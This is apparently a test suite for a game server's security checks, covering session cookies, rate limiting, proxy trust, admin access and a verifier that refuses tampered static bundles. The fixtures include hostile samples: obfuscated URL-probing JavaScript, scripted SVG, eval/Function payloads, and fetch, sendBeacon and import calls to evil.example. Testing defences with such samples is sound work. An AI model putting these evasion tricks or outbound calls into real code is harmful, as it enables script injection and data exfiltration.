  assert.match(buildWeb, /--include-realism-dev requires --dev-qa/);
});

test('§72 secure cookie erase clears both names; plain name ignored when secure', async t => {
  const ctx = await startApp(t, { publicOrigin: 'https://game.example.com', allowedOrigins: ['https://game.example.com'] });
  const issued = await api(ctx, 'POST', '/api/session', { body: {}, origin: 'https://game.example.com' });
  assert.equal(issued.res.status, 200);
  assert.match(issued.setCookie, /^__Host-elah_session=/);
  assert.match(issued.setCookie, /; Secure/);
  const token = issued.setCookie.split(';')[0].split('=')[1];
  // Plain-name presentation (subdomain toss) is not accepted as existing:
  // a fresh __Host- cookie is issued instead.
  const tossed = await api(ctx, 'POST', '/api/session', { body: {}, origin: 'https://game.example.com', cookie: `elah_session=${token}` });
  assert.equal(tossed.res.status, 200);
  assert.match(tossed.setCookie || '', /^__Host-elah_session=/);
  assert.notEqual(tossed.setCookie.split(';')[0].split('=')[1], token);
  // The real __Host- cookie is accepted without reissue.
  const again = await api(ctx, 'POST', '/api/session', { body: {}, origin: 'https://game.example.com', cookie: `__Host-elah_session=${token}` });
  assert.equal(again.res.status, 200);
  assert.equal(again.setCookie, null);
  // Erase clears both names, __Host- with Secure.
  const del = await api(ctx, 'DELETE', '/api/session', { origin: 'https://game.example.com', cookie: `__Host-elah_session=${token}` });
  assert.equal(del.res.status, 200);
  assert.match(del.setCookie, /__Host-elah_session=;[^,]*Max-Age=0; Secure/);
  assert.match(del.setCookie, /(?:^|, )elah_session=;[^,]*Max-Age=0/);
});

test('§72 per-peer cap wiring + shutdown lock order', async t => {
  const src = fs.readFileSync(new URL('../server.js', import.meta.url), 'utf8');
  assert.match(src, /config\.trustedProxies\.some\(rule => ipMatches\(peer, rule\)\)\) return;/);
  assert.match(src, /const key = abuseIpKey\(peer\); \/\/ IPv6 rotates inside its \/64/);
  assert.match(src, /server\.close\(\(\) => \{ instanceLock\.release\(\); resolve\(\); \}\)/);
  assert.doesNotMatch(src, /function shutdown\(\) \{\n    instanceLock\.release\(\);/);
  // Behavioural: lock stays held until shutdown resolves, then frees.
  const ctx = await startApp(t, {});
  assert.equal(ctx.app.instanceLock.held, true);
  const done = ctx.app.shutdown();
  assert.equal(ctx.app.instanceLock.held, true, 'lock held during shutdown');
  await done;
  assert.equal(ctx.app.instanceLock.held, false, 'lock released after close');
});

test('§73 nonce cap covers sustained budget; server QA parity + preview atomicity', async t => {
  assert.ok(MAX_NONCES > 120 * 120, 'cap exceeds 120/min x 120min sustained need');
  const src = fs.readFileSync(new URL('../server.js', import.meta.url), 'utf8');
  assert.match(src, /§73\/§78\/§84 parity with strip_qa FORBIDDEN/);
  assert.match(src, /htmlNorm/);
  assert.match(src, /external base/);
  assert.match(src, /for \(const k of \['q','challenge','nomusic','intro'\]\)/);
  assert.match(src, /const params = new URLSearchParams\(\);/);
  // A bundle whose game.js probes a gate with a backtick member access
  // must fail server verification and never be served as the public game.
  const ctx = await startApp(t, { staticDir: makeBundle(t, {
    gameJs: "const Q = (() => { const raw = new URLSearchParams(location.search); return raw; })(); for (const k of ['q','challenge','nomusic','intro']) {} const BOT = false; const QA_SPEED = 1; const BOT_MENU = false; const QA_RENDER = 1; const HD = 0; const LQ = null, LQO = null; const SHOT_X = 1; params[`get`](`online`);\n",
  }) });
  const res = await fetch(ctx.base + '/js/game.js');
  assert.equal(res.status, 503, 'tampered QA bundle fails closed');
  const preview = fs.readFileSync(new URL('../scripts/package_preview.sh', import.meta.url), 'utf8');
  assert.match(preview, /TMP_ZIP=/);
  assert.match(preview, /mv "\$TMP_ZIP" "\$OUT_DIR\/\$NAME\.zip"/);
  assert.doesNotMatch(preview, /rm -f "\$OUT_DIR\/\$NAME\.zip"/);
  assert.match(preview, /command -v unzip/);
  const previewDoc = fs.readFileSync(new URL('../docs/PREVIEW-PACKAGE.md', import.meta.url), 'utf8');
  for (const name of ['README-FIRST.md','BETA-INVITE-RECRUITMENT.md','BETA-FEEDBACK-TRIAGE.md','PLAY-LISTING-FINAL-DRAFT.md','ANDROID-VERSION-PACKAGE-DECISION.md'])
    assert.ok(previewDoc.includes(name), name);
});

test('§75 favicon/credits parity and empty-file range', async t => {
  const ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: {
    'favicon.ico': 'ICO', 'credits.txt': 'credits', 'assets/empty.png': '',
  } }) });
  let r = await fetch(ctx.base + '/favicon.ico');
  assert.equal(r.status, 200, 'favicon bundle verifies and serves');
  assert.match(r.headers.get('content-type') || '', /image\/x-icon/);
  await r.arrayBuffer();
  r = await fetch(ctx.base + '/credits.txt');
  assert.equal(r.status, 200);
  assert.equal(await r.text(), 'credits');
  for (const range of ['bytes=-5', 'bytes=0-']) {
    r = await fetch(ctx.base + '/assets/empty.png', { headers: { Range: range } });
    assert.equal(r.status, 416, range + ' on empty file is unsatisfiable');
    assert.equal(r.headers.get('content-range'), 'bytes */0');
    await r.arrayBuffer();
  }
});

test('§80 server parity: double-quoted concat probe, scripted SVG, weakened CSP refused', async t => {
  const evil = "const Q = (() => { const raw = new URLSearchParams(location.search); return raw; })(); for (const k of ['q','challenge','nomusic','intro']) {} const BOT = false; const QA_SPEED = 1; const BOT_MENU = false; const QA_RENDER = 1; const HD = 0; const LQ = null, LQO = null; const SHOT_X = 1; const v = new URLSearchParams(window[\"loc\"+\"ation\"][\"sea\"+\"rch\"]).get(atob(\"b25saW5l\"));\n";
  let ctx = await startApp(t, { staticDir: makeBundle(t, { gameJs: evil }) });
  assert.equal((await fetch(ctx.base + '/js/game.js')).status, 503, 'double-quoted concat gate probe fails closed');
  ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: { 'assets/card.svg': '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>' } }) });
  assert.equal((await fetch(ctx.base + '/index.html')).status, 503, 'scripted SVG fails closed');
  ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: { 'index.html': '<!doctype html><title>no csp</title>' } }) });
  assert.equal((await fetch(ctx.base + '/index.html')).status, 503, 'weakened/missing CSP meta fails closed');
});

test('§81 server parity: baseURI probe, meta-refresh quote, external manifest/CSS refused', async t => {
  let ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: { 'js/extra.js': 'if(document.baseURI.includes("online")){}\n' } }) });
  assert.equal((await fetch(ctx.base + '/index.html')).status, 503, 'baseURI gate probe fails closed');
  ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: { 'assets/card.svg': '<svg\nonload=alert(1)></svg>' } }) });
  assert.equal((await fetch(ctx.base + '/index.html')).status, 503, 'newline SVG handler fails closed');
  ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: { 'manifest.webmanifest': JSON.stringify({ start_url: 'https://evil.example/' }) } }) });
  assert.equal((await fetch(ctx.base + '/index.html')).status, 503, 'external manifest fails closed');
  ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: { 'style.css': '@import "https://evil.example/x.css";' } }) });
  assert.equal((await fetch(ctx.base + '/index.html')).status, 503, 'external CSS fails closed');
});

test('§84 server parity: benign CSS served, uppercase escape and manifest screenshots refused', async t => {
  let ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: {
    'style.css': '/* see url(https://example.invalid/x) */ .search .result{color:red}',
    'js/extra.js': 'const s = params.toString();\n',
  } }) });
  assert.equal((await fetch(ctx.base + '/index.html')).status, 200, 'builder-accepted CSS/JS must not 503 the site');
  ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: {
    'js/extra.js': "const u=location.href;if(u.includes('\\u006Fnline=1')){}\n",
  } }) });
  assert.equal((await fetch(ctx.base + '/index.html')).status, 503, 'uppercase-hex escape fails closed');
  ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: {
    'manifest.webmanifest': JSON.stringify({ start_url: './?online=1', screenshots: [{ src: 'https://evil.example/x.png' }] }),
  } }) });
  assert.equal((await fetch(ctx.base + '/index.html')).status, 503, 'manifest screenshots/online start_url fails closed');
  const t0 = Date.now();
  ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: { 'credits.html': '<base '.repeat(16000) } }) });
  assert.equal((await fetch(ctx.base + '/index.html')).status, 503, 'crafted unclosed base fails closed');
  assert.ok(Date.now() - t0 < 5000, 'crafted bundle must not hang startup verification');
});

test('§86 server parity: sea concat, String(location), navigation newline, nested script', async t => {
  for (const src of [
    "const q = location['sea' + 'rch'];\n",
    'const s = String(location);\n',
    "performance.getEntriesByType('navigation')\n[0].name;\n",
  ]) {
    const ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: { 'js/extra.js': src } }) });
    assert.equal((await fetch(ctx.base + '/index.html')).status, 503, src.trim());
  }
  const t0 = Date.now();
  let ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: {
    'credits.html': '<meta http-equiv="Content-Security-Policy" content="default-src \'self\'; script-src \'self\' \'sha256-ysRZfogXlxawiIWfKBuUvk70uo71lbSjpW3k4AQhWl8=\'; style-src \'self\' \'unsafe-inline\'; img-src \'self\' data: blob:; media-src \'self\' blob:; font-src \'self\' data:; connect-src \'self\' blob:; worker-src \'self\'; object-src \'none\'; base-uri \'none\'; form-action \'self\'; frame-src \'none\'">' + '<script>'.repeat(8000) + '</script>',
  } }) });
  assert.equal((await fetch(ctx.base + '/index.html')).status, 200, 'nested script text is one body');
  assert.ok(Date.now() - t0 < 5000, 'nested script bundle must not hang startup verification');
  ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: {
    'credits.html': '<meta http-equiv="Content-Security-Policy" content="default-src \'self\'; script-src \'self\' \'sha256-ysRZfogXlxawiIWfKBuUvk70uo71lbSjpW3k4AQhWl8=\'; style-src \'self\' \'unsafe-inline\'; img-src \'self\' data: blob:; media-src \'self\' blob:; font-src \'self\' data:; connect-src \'self\' blob:; worker-src \'self\'; object-src \'none\'; base-uri \'none\'; form-action \'self\'; frame-src \'none\'">' + '<script><script>const s = String(location);</script>',
  } }) });
  assert.equal((await fetch(ctx.base + '/index.html')).status, 503, 'probe in outermost body fails closed');
});

test('§96 verified build-manifest served from snapshot; restored hero/date held to creation rules', async (t) => {
  const ctx = await startApp(t);
  const m = await api(ctx, 'GET', '/build-manifest.json');
  assert.equal(m.res.status, 200, 'SW install manifest fetch must not 404 on node hosting (§93 copy-forward)');
  assert.equal(m.json.qaStripped, true);
  assert.match(m.res.headers.get('cache-control') || '', /no-cache/);
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'elah-store96-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const row = (id, hero, date) => ({ id, name: 'Delight', hero, level: 1, kills: 5, time: 60, verified: true, date });
  fs.writeFileSync(path.join(dir, 'leaderboard.json'), JSON.stringify({ version: 1, usedNonces: {}, scores: [
    row('ok', 'david', '2026-12-20'), row('bad-hero', 'admin', '2026-12-20'),
    row('rollover', 'david', '2026-02-31'), row('future', 'david', '2999-01-01'),
  ] }));
  const store = new LeaderboardStore(dir);
  assert.deepEqual(store.listScores({}).map(r => [r.hero, r.date]), [['david', '2026-12-20']], 'tampered hero/rollover/future rows dropped on restore');
});

test('§100 server parity: hash gate-probe spellings refused, #coop= allowed', async t => {
  for (const src of [
    "if (location.hash.slice(1) === 'online') {}\n",
    "if (location.hash.endsWith('bot')) {}\n",
  ]) {
    const ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: { 'js/extra.js': src } }) });
    assert.equal((await fetch(ctx.base + '/index.html')).status, 503, src.trim());
  }
  const ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: { 'js/extra.js': "if (location.hash.startsWith('#coop=')) {}\n" } }) });
  assert.equal((await fetch(ctx.base + '/index.html')).status, 200, 'shipped #coop= probe stays allowed');
});

test('§101 admin loopback refuses untrusted forwarded headers', async t => {
  const ADMIN = 'local-admin-token-at-least-32-characters';
  const ctx = await startApp(t, { moderationAdmin: true, adminToken: ADMIN });
  const get = headers => fetch(ctx.base + '/api/admin/moderation', { headers: { 'X-ELAH-Admin': ADMIN, ...headers } });
  assert.equal((await get({})).status, 200, 'direct loopback admin works');
  assert.equal((await get({ 'X-Forwarded-For': '203.0.113.9' })).status, 404, 'untrusted XFF must not inherit loopback');
  assert.equal((await get({ Forwarded: 'for=203.0.113.9;proto=https' })).status, 404, 'RFC Forwarded must not inherit loopback');
  assert.equal((await get({ 'X-Forwarded-Proto': 'https' })).status, 404, 'untrusted forwarded proto refuses');
});

test('§103 malformed trusted-proxy CIDR never trusts all; expanded IPv6 proxy matches exact rule', async t => {
  // '203.0.113.0/' used to parse bits as Number('')===0 => /0 trust-all,
  // so spoofed XFF rotated the api bucket. Now the peer stays the client.
  const bad = await startApp(t, { apiRateLimit: 1, trustedProxies: ['203.0.113.0/'] });
  const getBad = xff => fetch(bad.base + '/api/leaderboard', { headers: { 'X-Forwarded-For': xff } });
  assert.equal((await getBad('198.51.100.7')).status, 200);
  assert.equal((await getBad('198.51.100.8')).status, 429, 'malformed CIDR must not trust spoofed XFF');
  // Same trusted proxy written expanded in the chain must match the
  // compressed exact rule, so distinct clients keep distinct buckets.
  const ok = await startApp(t, { apiRateLimit: 1, trustedProxies: ['127.0.0.1', '2001:db8::1'] });
  const getOk = client => fetch(ok.base + '/api/leaderboard',
    { headers: { 'X-Forwarded-For': `${client}, 2001:0db8:0000:0000:0000:0000:0000:0001` } });
  assert.equal((await getOk('198.51.100.7')).status, 200);
  assert.equal((await getOk('198.51.100.8')).status, 200, 'expanded IPv6 proxy is trusted, clients differ');
  assert.equal((await getOk('198.51.100.8')).status, 429, 'same client still limited');
});

test('§104 hiding a score backfills the board from the retained buffer', t => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'elah-store104-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = new LeaderboardStore(dir);
  for (let i = 0; i < 101; i++)
    store.addScore({ id: 's' + i, name: 'A', hero: 'david', level: 1, kills: 200 - i, time: 60, date: '2026-12-23' });
  assert.equal(store.listScores({ limit: 100, level: 1 }).length, 100);
  store.setScoreHidden('s0', true);
  const board = store.listScores({ limit: 100, level: 1 });
  assert.equal(board.length, 100, 'former 101st promoted into the board');
  assert.equal(board[99].kills, 100);
});

test('§105 server parity: aliased URL href/dynamic code refused, function() allowed', async t => {
  for (const src of [
    "const u = new URL(location.href); const h = u.href;\n",
    "const u = new URL(location); const s = String(u);\n",
    "eval('x');\n",
    "const F = Function('return 1');\n",
    "el.innerHTML = '<img src=\"https://evil.example/x.png\">';\n",
  ]) {
    const ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: { 'js/extra.js': src } }) });
    assert.equal((await fetch(ctx.base + '/index.html')).status, 503, src.trim());
  }
  const ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: { 'js/extra.js': "const f = function() { return 1; };\n" } }) });
  assert.equal((await fetch(ctx.base + '/index.html')).status, 200, 'ordinary function() stays allowed');
});

test('§106 server gate applies full patterns to normalised JS; GLB uri and hide-pin', async t => {
  for (const src of [
    "fetch('\\u0068ttps://evil.example/x');",
    "\\u0065val('1');",
    "new \\u0046unction('return 1')();",
    "el['src']='https://evil.example/x.png';",
    "navigator['sendBeacon']('https://evil.example/');",
    "cache.add('https://evil.example/x');",
    "importScripts('https://evil.example/x.js');",
  ]) {
    const ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: { 'js/extra.js': src } }) });
    assert.equal(ctx.app.staticReady, false, src);
  }
  const j = Buffer.from(JSON.stringify({ buffers: [{ uri: 'https://evil.example/b.bin' }] }));
  const pad = (4 - (j.length % 4)) % 4; const head = Buffer.alloc(20);
  head.write('glTF', 0, 'ascii'); head.writeUInt32LE(2, 4); head.writeUInt32LE(20 + j.length + pad, 8);
  head.writeUInt32LE(j.length + pad, 12); head.write('JSON', 16, 'ascii');
  const glbCtx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: { 'assets/evil.glb': Buffer.concat([head, j, Buffer.alloc(pad, 0x20)]) } }) });
  assert.equal(glbCtx.app.staticReady, false, 'external GLB uri must not verify');
  // Hide/restore pin: target survives retention and the audited result is real.
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'elah-hide-pin-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = new LeaderboardStore(dir);
  store.data.scores = [
    ...Array.from({ length: 130 }, (_, i) => ({ id: 'top' + i, name: 'T', hero: 'david', level: 1, kills: 50, time: 18, date: '2026-12-23', hidden: true })),
    { id: 'target', name: 'Low', hero: 'david', level: 1, kills: 0, time: 7200, date: '2026-12-23' },
  ];
  const hidden = store.setScoreHidden('target', true);
  assert.equal(hidden.hidden, true);
  assert.ok(store.getScore('target'), 'hide must not silently delete its target');
  const restored = store.setScoreHidden('target', false);
  assert.equal(restored.hidden, false);
  assert.ok(store.getScore('target'), 'restore must not silently delete its target');
});

test('§108 cross-origin GET API flood charges bad-origin bucket, not victim buckets', async t => {
  const ctx = await startApp(t);
  for (let i = 0; i < 95; i++) {
    const r = await api(ctx, 'GET', '/api/leaderboard', { origin: 'https://evil.example' });
    assert.equal(r.res.status, 403, 'disallowed-origin read refused');
  }
  for (let i = 0; i < 50; i++) {
    const r = await api(ctx, 'GET', '/api/nope', { origin: 'https://evil.example' });
    assert.equal(r.res.status, 403);
  }
  const legit = await api(ctx, 'GET', '/api/leaderboard');
  assert.equal(legit.res.status, 200, 'victim board/api buckets untouched by evil-origin reads');
  const noOrigin = await api(ctx, 'GET', '/api/leaderboard', { origin: null });
  assert.equal(noOrigin.res.status, 200, 'absent Origin read stays allowed for non-browser clients');
});

test('§109 invalid HTTP attempts do not eat shared NAT buckets', async t => {
  const nowRef = { t: Date.now() };
  const ctx = await startApp(t, { apiRateLimit: 100000 }, nowRef);
  // 15 unauthenticated invalid scores (the whole score bucket), then a
  // valid submission from the same IP must still land.
  for (let i = 0; i < 15; i++)
    assert.equal((await api(ctx, 'POST', '/api/score', { body: {} })).res.status, 401);
  const cookie = await guestCookie(ctx);
  // 30 invalid run mints, then a valid mint.
  for (let i = 0; i < 30; i++)
    assert.equal((await api(ctx, 'POST', '/api/runs', { body: { level: 99 }, cookie })).res.status, 400);
  const run = await api(ctx, 'POST', '/api/runs', { body: { level: 1 }, cookie });
  assert.equal(run.res.status, 201, 'valid run after invalid same-IP mints');
  nowRef.t += 65_000;
  const ok = await api(ctx, 'POST', '/api/score', {
    body: { name: 'Delight', hero: 'david', level: 1, kills: 18, time: 60, token: run.json.token }, cookie });
  assert.equal(ok.res.status, 201, 'valid score after invalid same-IP attempts');
  // 90 invalid board queries, then a valid read.
  for (let i = 0; i < 90; i++)
    assert.equal((await api(ctx, 'GET', '/api/leaderboard?limit=0')).res.status, 400);
  assert.equal((await api(ctx, 'GET', '/api/leaderboard')).res.status, 200,
    'valid board read after invalid same-IP queries');
  // Reconnects with an existing session do not eat the minting bucket:
  // 35 reconnects, then a fresh guest still gets a session.
  for (let i = 0; i < 35; i++)
    assert.equal((await api(ctx, 'POST', '/api/session', { body: {}, cookie })).res.status, 200);
  assert.equal((await api(ctx, 'POST', '/api/session', { body: {} })).res.status, 200,
    'fresh session after same-IP reconnects');
});

test('§109 server gate refuses side-effect import and non-game raw-query alias', async t => {
  for (const extraFiles of [
    { 'js/net.js': "import 'https://evil.example/x.js';\n" },
    { 'js/net.js': "a.ping = 'https://evil.example/p';\n" },
    { 'js/net.js': 'const q = location.pathname + location.search;\n' },
  ]) {
    const ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles }) });
    assert.equal((await rawGet(ctx, '/js/net.js')).status, 503, JSON.stringify(extraFiles));
  }
});
